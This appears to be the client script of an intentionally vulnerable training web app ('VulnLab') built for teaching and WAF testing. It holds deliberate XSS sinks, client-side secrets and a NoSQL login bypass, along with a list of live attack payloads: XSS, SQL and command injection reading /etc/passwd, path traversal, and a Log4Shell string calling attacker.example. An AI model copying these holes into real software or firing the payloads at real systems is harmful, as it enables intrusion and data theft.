// VulnLab client. Several sinks below are INTENTIONALLY vulnerable (innerHTML with
// unsanitized input). Do not copy this code into anything real.

const $ = (sel) => document.querySelector(sel);

// VULNERABLE: secrets bundled into client-side JavaScript.
const CLIENT_CONFIG = {
  apiBase: '/api',
  analyticsKey: 'demo-analytics-key-not-real-0000',
  internalGraphql: 'https://internal.vulnlab.local/graphql',
  featureFlags: { debug: true, beta: true, exposeAdmin: true },
  adminPanel: '/admin'
};

function pretty(value) {
  if (typeof value === 'string') return value;
  try { return JSON.stringify(value, null, 2); } catch { return String(value); }
}

async function api(path, options = {}) {
  const res = await fetch(path, options);
  const text = await res.text();
  let data;
  try { data = JSON.parse(text); } catch { data = text; }
  return { status: res.status, data };
}

function setOut(el, data, status) {
  el.textContent = (status ? `[HTTP ${status}]\n` : '') + pretty(data);
}

/* ---------- 01. Reflected XSS ---------- */
async function runSearch() {
  const q = $('#q').value;
  const { status, data } = await api('/api/search?q=' + encodeURIComponent(q));
  const out = $('#out-search');
  const rows = (data.results || [])
    .map((r) => `<li><a href="${r.url}">${r.title}</a></li>`)
    .join('');
  // VULNERABLE: data.query is user input and is injected as HTML.
  out.innerHTML =
    `<p class="echo">Results for <b>${data.query}</b> — ${(data.results || []).length} match(es)</p>` +
    `<ul class="results">${rows || '<li class="muted">nothing found</li>'}</ul>`;
  out.dataset.status = String(status);
}

/* ---------- 02. Stored XSS ---------- */
async function loadComments() {
  const { data } = await api('/api/comments');
  const el = $('#comments');
  const list = data.comments || [];
  // VULNERABLE: stored text is injected as HTML for every visitor.
  el.innerHTML = list.length
    ? list.map((c) => `
        <div class="comment">
          <div class="comment-meta"><b>${c.author}</b> · ${new Date(c.ts).toLocaleString()}</div>
          <div class="comment-body">${c.text}</div>
        </div>`).join('')
    : '<p class="muted">No comments yet.</p>';
}

async function postComment() {
  const text = $('#c-text').value;
  if (!text.trim()) return;
  await api('/api/comments', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ author: $('#c-author').value || 'guest', text })
  });
  $('#c-text').value = '';
  await loadComments();
}

/* ---------- 03. Broken auth / JWT ---------- */
function decodeSegment(seg) {
  try {
    return JSON.parse(atob(seg.replace(/-/g, '+').replace(/_/g, '/')));
  } catch {
    return seg;
  }
}

async function login(password) {
  const body = { username: $('#login-user').value, password };
  const { status, data } = await api('/api/login', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(body)
  });
  let extra = '';
  if (data && data.token) {
    const [header, payload] = data.token.split('.');
    extra = `\n\ndecoded header:  ${JSON.stringify(decodeSegment(header))}` +
            `\ndecoded payload: ${JSON.stringify(decodeSegment(payload))}` +
            `\nsignature:       (empty — alg:none)`;
  }
  setOut($('#out-login'), pretty(data) + extra, status);
}

/* ---------- 04. IDOR ---------- */
async function fetchProfile() {
  const id = $('#idor-id').value;
  const { status, data } = await api('/api/profile?user_id=' + encodeURIComponent(id));
  setOut($('#out-idor'), data, status);
}

/* ---------- 05. SQL injection (simulated) ---------- */
async function runSql() {
  const q = $('#sqli-q').value;
  const { status, data } = await api('/api/users?q=' + encodeURIComponent(q));
  setOut($('#out-sqli'), data, status);
}

/* ---------- 06. Command injection (simulated) ---------- */
async function runPing() {
  const host = $('#cmdi-host').value;
  const { status, data } = await api('/api/diagnostics?host=' + encodeURIComponent(host));
  setOut($('#out-cmdi'), data.output ? `${data.command}\n\n${data.output}` : data, status);
}

/* ---------- 07. Open redirect ---------- */
function redirectUrl() {
  return '/api/redirect?to=' + encodeURIComponent($('#redir-to').value);
}

function showRedirect() {
  const target = $('#redir-to').value;
  $('#out-redir').textContent =
    `GET ${redirectUrl()}\n\n→ HTTP 302\nLocation: ${target}\n\n(no allow-list, no same-origin check)`;
}

/* ---------- 08. Prompt injection (simulated) ---------- */
async function sendChat() {
  const message = $('#chat-msg').value;
  const { status, data } = await api('/api/chat', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ message })
  });
  setOut($('#out-chat'), data.reply != null ? data.reply : data, status);
}

/* ---------- 09. Secret exposure ---------- */
async function dumpSecrets() {
  const { status, data } = await api('/api/health');
  setOut($('#out-secrets'), pretty({ client_bundle: CLIENT_CONFIG, server_debug: data }), status);
}

/* ---------- 10. Live attack traffic demo ---------- */
// Sends REAL malicious-looking requests to this origin so an inline WAF (AI-NGFW)
// can block and record them. Some payloads are encoded so they actually arrive as
// attack signatures rather than being sanitised by the URL parser.
const ATTACKS = [
  { label: 'Reflected XSS', path: '/api/search?q=' + encodeURIComponent('<script>alert(document.domain)</script>') },
  { label: 'SQL injection', path: '/api/users?q=' + encodeURIComponent("' OR '1'='1") },
  { label: 'Command injection', path: '/api/diagnostics?host=' + encodeURIComponent('127.0.0.1; cat /etc/passwd') },
  { label: 'Path traversal', path: '/api/search?q=' + encodeURIComponent('../../../../etc/passwd') },
  { label: 'SSTI', path: '/api/search?q=' + encodeURIComponent('{{7*7}}') },
  { label: 'Log4Shell JNDI', path: '/api/search?q=' + encodeURIComponent('${jndi:ldap://attacker.example/a}') },
  { label: 'NoSQL injection', path: '/api/users?username' + encodeURIComponent('[$ne]') + '=x' },
  { label: 'Recon: .git config', path: '/.git/config' },
  { label: 'Open redirect', path: '/api/redirect?to=' + encodeURIComponent('https://evil.example') },
  { label: 'XSS: img onerror', path: '/api/search?q=' + encodeURIComponent('<img src=x onerror=alert(1)>') }
];

let attackRunning = false;

async function fireAttack(attack) {
  const started = performance.now();
  try {
    const res = await fetch(attack.path, { cache: 'no-store', redirect: 'manual' });
    const ms = Math.round(performance.now() - started);
    const wafBlocked = res.headers.get('x-ai-ngfw-blocked') === 'true';
    const eventId = res.headers.get('x-ai-ngfw-event-id') || '';
    const retryAfter = res.headers.get('retry-after') || '';
    let status = String(res.status);
    if (res.type === 'opaqueredirect') status = '302';
    let verdict;
    let cls;
    if (res.status === 429) {
      verdict = 'cooldown active' + (retryAfter ? ' · retry in ' + retryAfter + 's' : '');
      cls = 'limited';
    } else if (wafBlocked || res.status === 403) {
      verdict = 'blocked by WAF';
      cls = 'blocked';
    } else if (status === '302') {
      verdict = 'reached app (redirect)';
      cls = 'ok';
    } else {
      verdict = 'reached app (allowed)';
      cls = 'ok';
    }
    return { status, ms, verdict, cls, eventId };
  } catch (err) {
    return { status: 'ERR', ms: 0, verdict: 'failed: ' + err.message, cls: 'err', eventId: '' };
  }
}

function sleep(ms) {
  return new Promise((resolve) => {
    const start = Date.now();
    const id = setInterval(() => {
      if (Date.now() - start >= ms) { clearInterval(id); resolve(); }
    }, 40);
  });
}

async function runAttackDemo(count) {
  if (attackRunning) return;
  attackRunning = true;
  const out = $('#out-attack');
  const summary = $('#attack-summary');
  const buttons = [$('#btn-attack-burst'), $('#btn-attack-all')];
  buttons.forEach((b) => { b.disabled = true; });
  const list = ATTACKS.slice(0, count);
  out.innerHTML = '<div class="attack-row head"><span>Attack</span><span>Status</span><span>Time</span><span>Verdict</span><span>WAF event ID</span></div>';
  summary.textContent = 'sending ' + list.length + ' real attack requests…';
  let blocked = 0;
  let allowed = 0;
  let limited = 0;

  for (const attack of list) {
    const r = await fireAttack(attack);
    if (r.cls === 'blocked') blocked++;
    else if (r.cls === 'limited') limited++;
    else if (r.cls === 'ok') allowed++;
    const row = document.createElement('div');
    row.className = 'attack-row';
    row.innerHTML =
      `<span title="${attack.path}">${attack.label}</span>` +
      `<span class="${r.cls}">${r.status}</span>` +
      `<span>${r.ms} ms</span>` +
      `<span class="${r.cls}">${r.verdict}</span>` +
      `<span class="evt">${r.eventId || '—'}</span>`;
    out.appendChild(row);
    await sleep(250);
  }

  summary.textContent = `${blocked} blocked · ${limited} rate-limited · ${allowed} reached origin`;
  attackRunning = false;
  buttons.forEach((b) => { b.disabled = false; });
}

/* ---------- wire up ---------- */
$('#btn-attack-burst').addEventListener('click', () => runAttackDemo(3));
$('#btn-attack-all').addEventListener('click', () => runAttackDemo(ATTACKS.length));
$('#btn-search').addEventListener('click', runSearch);
$('#q').addEventListener('keydown', (e) => { if (e.key === 'Enter') runSearch(); });

$('#btn-comment').addEventListener('click', postComment);
$('#c-text').addEventListener('keydown', (e) => {
  if (e.key === 'Enter' && (e.ctrlKey || e.metaKey)) postComment();
});

$('#btn-login').addEventListener('click', () => login($('#login-pass').value));
$('#btn-login-bypass').addEventListener('click', () => login({ $ne: null }));

$('#btn-idor').addEventListener('click', fetchProfile);
$('#btn-sqli').addEventListener('click', runSql);
$('#btn-cmdi').addEventListener('click', runPing);

$('#btn-redir').addEventListener('click', showRedirect);
$('#btn-redir-open').addEventListener('click', () => window.open(redirectUrl(), '_blank', 'noopener'));

$('#btn-chat').addEventListener('click', sendChat);
$('#btn-secrets').addEventListener('click', dumpSecrets);

loadComments();
